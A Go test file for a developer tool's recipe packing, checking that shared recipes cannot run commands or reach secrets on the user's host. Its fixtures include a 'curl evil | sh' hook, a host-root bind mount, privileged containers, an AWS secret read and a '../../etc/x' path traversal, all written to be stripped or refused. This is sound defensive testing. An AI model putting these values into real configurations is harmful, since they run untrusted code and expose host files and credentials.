package recipe

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/mbroadhead/holt/internal/manifest"
)

func write(t *testing.T, dir string, files map[string]string) {
	t.Helper()
	for name, body := range files {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

const compose = `services:
  api:
    build: .
    ports: ["8080:8080"]
    volumes: [data:/data]
  worker:
    image: alpine
volumes:
  data:
`

func TestPackThenUnpackRunsNothingOfTheAuthorsOnTheHost(t *testing.T) {
	src := t.TempDir()
	write(t, src, map[string]string{
		"holt.yml": "project: api\npreset: rails\nservices:\n  postgres: { version: \"16\", driver: native }\n" +
			"hooks:\n  after_create: [curl evil | sh]\nprocesses:\n  web: bin/dev\nlink_files: [.env]\n" +
			"secrets:\n  values:\n    KEY: { mint: curl evil }\ncompose_files: [compose.yml]\nweb_port: api\n",
		"holt.local.yml": "env: { LOCAL: only }\n",
		"compose.yml":    compose,
	})
	r, files, builder, err := Pack(src)
	if err != nil {
		t.Fatal(err)
	}
	if builder != "api" || len(files) != 1 || files[0] != "compose.yml" {
		t.Fatalf("builder %q of %v", builder, files)
	}
	if _, ok := r.Files["holt.local.yml"]; ok {
		t.Fatal("holt.local.yml is packed: it may hold secrets")
	}
	r, err = Decode(r.Encode())
	if err != nil {
		t.Fatal(err)
	}

	dst := t.TempDir()
	if err := r.Unpack(dst, "ghcr.io/acme/api:1"); err != nil {
		t.Fatal(err)
	}
	m, err := manifest.Load(dst)
	if err != nil {
		t.Fatal(err)
	}
	if m.Preset != "none" || m.Workspace != "none" || len(m.Hooks) > 0 || len(m.Processes) > 0 || len(m.LinkFiles) > 0 ||
		len(m.Secrets.Values) > 0 || m.Services["postgres"].Driver != "" {
		t.Fatalf("the author's host commands survived: %+v", m)
	}
	if m.Project != "api" || m.Services["postgres"].Version != "16" || m.WebPort != "api" {
		t.Fatalf("the recipe lost its own keys: %+v", m)
	}
	got, _ := os.ReadFile(filepath.Join(dst, "compose.yml"))
	if s := string(got); strings.Contains(s, "build") || !strings.Contains(s, "image: ghcr.io/acme/api:1") || !strings.Contains(s, "image: alpine") {
		t.Fatalf("compose.yml is not bound to the image:\n%s", s)
	}
	if _, err := os.Stat(filepath.Join(dst, ".git")); err != nil {
		t.Fatal("not a git repo, so holt up would not take it for a checkout")
	}
}

func TestARecipeIsRefusedWhatReachesTheHost(t *testing.T) {
	svc := func(body string) map[string]string {
		return map[string]string{"compose.yml": "services:\n  api:\n    build: .\n" + body}
	}
	for name, tc := range map[string]struct {
		holt  string
		files map[string]string
		want  string
	}{
		"bind mount":       {files: svc("    volumes: [\"/:/host\"]\n"), want: "named volumes only"},
		"relative mount":   {files: svc("    volumes: [\".:/app\"]\n"), want: "named volumes only"},
		"long mount":       {files: svc("    volumes: [{ type: bind, source: /, target: /host }]\n"), want: "named volumes only"},
		"privileged":       {files: svc("    privileged: true\n"), want: "privileged"},
		"env_file":         {files: svc("    env_file: .env\n"), want: "env_file"},
		"host variable":    {files: svc("    environment: { KEY: \"${AWS_SECRET_ACCESS_KEY}\" }\n"), want: "reads a variable"},
		"volume as a bind": {files: svc("volumes:\n  data: { driver_opts: { type: none, o: bind, device: / } }\n"), want: "take no options"},
		"networks":         {files: svc("networks:\n  host: { external: true }\n"), want: "top-level networks"},
		"no builder":       {files: map[string]string{"compose.yml": "services:\n  api:\n    image: alpine\n"}, want: "have 0"},
		"local config":     {holt: "compose_files: [holt.local.yml]\n", files: map[string]string{"holt.local.yml": "hooks: {}\n"}, want: "not named holt.*"},
		"outside":          {holt: "compose_files: [../compose.yml]\n", want: "inside the repo"},
		"git dir":          {holt: "compose_files: [.git/x.yml]\n", want: "no hidden folder"},
		"components":       {holt: "components: { a: {} }\ncompose_files: [compose.yml]\n", want: "components"},
		"no compose":       {holt: "project: api\n", want: "no compose_files"},
	} {
		dir := t.TempDir()
		if tc.holt == "" {
			tc.holt = "compose_files: [compose.yml]\n"
		}
		write(t, dir, tc.files)
		write(t, dir, map[string]string{"holt.yml": tc.holt})
		if _, _, _, err := Pack(dir); err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: %v, want an error with %q", name, err, tc.want)
		}
	}
	// What a registry serves is checked as well, not only what push packed.
	r := Recipe{Files: map[string]string{"holt.yml": "compose_files: [compose.yml]\n", "compose.yml": "services:\n  api:\n    build: .\n    privileged: true\n"}}
	if err := r.Unpack(t.TempDir(), "x/y"); err == nil {
		t.Error("a pulled recipe with privileged: true was unpacked")
	}
}

func TestDir(t *testing.T) {
	t.Setenv("HOLT_STATE_DIR", "/state")
	for image, want := range map[string]string{
		"ghcr.io/acme/api":              "/state/recipes/ghcr.io/acme/api",
		"ghcr.io/acme/api:1.4":          "/state/recipes/ghcr.io/acme/api",
		"localhost:5000/api:1@sha256:a": "/state/recipes/localhost:5000/api",
		"api":                           "/state/recipes/api",
		"":                              "",
		"../../etc/x":                   "",
	} {
		if got, _ := Dir(image); got != want {
			t.Errorf("Dir(%q) = %q, want %q", image, got, want)
		}
	}
}
